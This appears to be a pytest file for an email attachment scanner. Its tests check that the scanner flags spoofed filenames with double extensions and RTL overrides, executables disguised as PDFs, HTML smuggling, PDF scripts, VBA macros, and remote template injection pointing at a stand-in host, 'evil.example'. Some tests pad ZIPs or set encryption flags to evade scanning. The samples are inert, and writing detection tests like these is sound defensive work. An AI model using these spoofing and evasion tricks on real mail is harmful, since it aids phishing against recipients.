"""Tests for pure-Python static attachment analysis (threadline/attachments.py)."""

from __future__ import annotations

import hashlib
import io
import zipfile
from email.message import EmailMessage

from threadline.attachments import analyze_attachments
from threadline.models import BAD, INFO, OK, WARN
from threadline.parser import parse_email


def _att(name: str, data: bytes = b"", content_type: str = "application/octet-stream") -> tuple[dict, dict]:
    digest = hashlib.sha256(data).hexdigest()
    meta = {"filename": name, "content_type": content_type, "size": len(data), "sha256": digest}
    blob = {**meta, "data": data}
    return meta, blob


def _make_zip(entries: dict[str, bytes], password: bool = False) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for fname, content in entries.items():
            zf.writestr(fname, content)
    raw = bytearray(buf.getvalue())
    if password:
        # Set bit 0 (encrypted flag) in the local file header & central directory for unit test.
        idx = raw.find(b"PK\x03\x04")
        if idx >= 0:
            raw[idx + 6] |= 0x01
        cidx = raw.find(b"PK\x01\x02")
        if cidx >= 0:
            raw[cidx + 8] |= 0x01
    return bytes(raw)


def test_no_attachments_returns_ok():
    res = analyze_attachments([])
    assert len(res) == 1
    assert res[0].severity == OK


def test_double_extension_and_rtl_override_flagged_bad():
    m1, b1 = _att("invoice.pdf.exe", b"MZ\x90\x00")
    m2, b2 = _att("report\u202ecod.exe", b"hello")
    res = analyze_attachments([m1, m2], [b1, b2])
    assert all(f.severity == BAD for f in res)
    assert "Double-extension" in res[0].title
    assert "Filename spoofing" in res[1].title


def test_magic_byte_mismatch_catches_disguised_executable():
    m, b = _att("statement.pdf", b"MZ\x90\x00\x03\x00", "application/pdf")
    res = analyze_attachments([m], [b])
    assert res[0].severity == BAD
    assert "Disguised attachment" in res[0].title


def test_html_smuggling_and_plain_html():
    m1, b1 = _att("receipt.html", b"<html><script>const b = new Blob(['x']);</script></html>", "text/html")
    m2, b2 = _att("notice.html", b"<html><body><p>Hello world</p></body></html>", "text/html")
    res = analyze_attachments([m1, m2], [b1, b2])
    assert res[0].severity == BAD and "smuggling" in res[0].title.lower()
    assert res[1].severity == WARN and "HTML" in res[1].title


def test_pdf_active_script_and_open_action():
    m1, b1 = _att("doc.pdf", b"%PDF-1.7\n1 0 obj << /JavaScript (app.alert(1)) >>", "application/pdf")
    m2, b2 = _att("form.pdf", b"%PDF-1.7\n1 0 obj << /OpenAction 2 0 R >>", "application/pdf")
    res = analyze_attachments([m1, m2], [b1, b2])
    assert res[0].severity == BAD
    assert res[1].severity == WARN


def test_ooxml_vba_macro_and_external_template_injection():
    macro_docx = _make_zip({"word/document.xml": b"<w:document/>", "word/vbaProject.bin": b"VBA"})
    ext_docx = _make_zip({
        "word/document.xml": b"<w:document/>",
        "word/_rels/settings.xml.rels": b'<Relationships><Relationship TargetMode="External" Target="https://evil.example/t.dotm"/></Relationships>',
    })
    m1, b1 = _att("q4.docx", macro_docx)
    m2, b2 = _att("contract.docx", ext_docx)
    res = analyze_attachments([m1, m2], [b1, b2])
    assert res[0].severity == BAD and "macro" in res[0].title.lower()
    assert res[1].severity == BAD and "template" in res[1].title.lower()


def test_zip_nested_executable_encrypted_and_bounds():
    bad_zip = _make_zip({"invoice/readme.txt": b"hi", "invoice/run.js": b"WScript"})
    enc_zip = _make_zip({"secret.txt": b"data"}, password=True)
    many_zip = _make_zip({f"file_{i}.txt": b"ok" for i in range(130)})

    m1, b1 = _att("docs.zip", bad_zip)
    m2, b2 = _att("locked.zip", enc_zip)
    m3, b3 = _att("many.zip", many_zip)
    res = analyze_attachments([m1, m2, m3], [b1, b2, b3])
    assert res[0].severity == BAD and "ZIP" in res[0].title
    assert res[1].severity == WARN and "Password-protected" in res[1].title
    assert res[2].severity == WARN


def test_benign_pdf_is_info():
    m, b = _att("agenda.pdf", b"%PDF-1.4\n1 0 obj << /Type /Catalog >>", "application/pdf")
    res = analyze_attachments([m], [b])
    assert res[0].severity == INFO
    assert res[0].title == "Attachment present"


def test_parser_extracts_attachment_blobs_for_mime_email():
    msg = EmailMessage()
    msg["From"] = "sender@example.com"
    msg["To"] = "user@example.com"
    msg["Subject"] = "Test"
    msg.set_content("See attached.")
    msg.add_attachment(b"%PDF-1.7\n/Launch", maintype="application", subtype="pdf", filename="scan.pdf")
    parsed = parse_email(msg.as_bytes())
    assert len(parsed.attachments) == 1
    assert len(parsed.attachment_blobs) == 1
    assert parsed.attachment_blobs[0]["data"].startswith(b"%PDF-1.7")
    findings = analyze_attachments(parsed.attachments, parsed.attachment_blobs)
    assert findings[0].severity == BAD


def test_omitted_large_blob_does_not_mismatch_positional_attachment():
    large_meta, _ = _att("video.mp4", b"0" * 16, "video/mp4")
    evil_meta, evil_blob = _att("evil.pdf", b"%PDF-1.7\n/JavaScript (1)", "application/pdf")
    res = analyze_attachments([large_meta, evil_meta], [evil_blob])
    assert res[0].severity == INFO
    assert res[0].title == "Attachment present"
    assert res[1].severity == BAD


def test_corrupt_rels_deflate_stream_returns_warn_instead_of_crashing():
    raw = bytearray(_make_zip({
        "word/document.xml": b"<w:document/>",
        "word/_rels/settings.xml.rels": b"<Relationships>" + b"A" * 500 + b"</Relationships>",
    }))
    # Corrupt bytes inside the second compressed member's payload before central directory.
    cdir = raw.find(b"PK\x01\x02")
    assert cdir > 20
    raw[cdir - 10] ^= 0xFF
    raw[cdir - 9] ^= 0xFF
    m, b = _att("broken.docx", bytes(raw))
    res = analyze_attachments([m], [b])
    assert res[0].severity == WARN
    assert "Corrupt" in res[0].title


def test_zip_evasion_past_100_entries_and_dummy_encrypted_entry():
    padded_entries = {f"pad_{i:03d}.txt": b"x" for i in range(110)}
    padded_entries["word/vbaProject.bin"] = b"VBA"
    padded_docx = _make_zip(padded_entries)
    m1, b1 = _att("padded.docx", padded_docx)

    # First entry encrypted, second entry unencrypted external .rels template.
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("dummy.txt", b"secret")
        zf.writestr(
            "word/_rels/settings.xml.rels",
            b'<Relationships><Relationship TargetMode="External" Target="https://evil.example/t.dotm"/></Relationships>',
        )
    raw = bytearray(buf.getvalue())
    l0 = raw.find(b"PK\x03\x04")
    c0 = raw.find(b"PK\x01\x02")
    raw[l0 + 6] |= 0x01
    raw[c0 + 8] |= 0x01
    m2, b2 = _att("mixed.docx", bytes(raw))

    res = analyze_attachments([m1, m2], [b1, b2])
    assert res[0].severity == BAD and "macro" in res[0].title.lower()
    assert res[1].severity == BAD and "template" in res[1].title.lower()


def test_trailing_space_and_dot_extensions_still_flagged():
    m1, b1 = _att("payload.js ", b"console.log(1);")
    m2, b2 = _att("lure.html.", b"<html><script>eval('x')</script></html>")
    res = analyze_attachments([m1, m2], [b1, b2])
    assert res[0].severity == BAD and "Executable" in res[0].title
    assert res[1].severity == BAD and "smuggling" in res[1].title.lower()
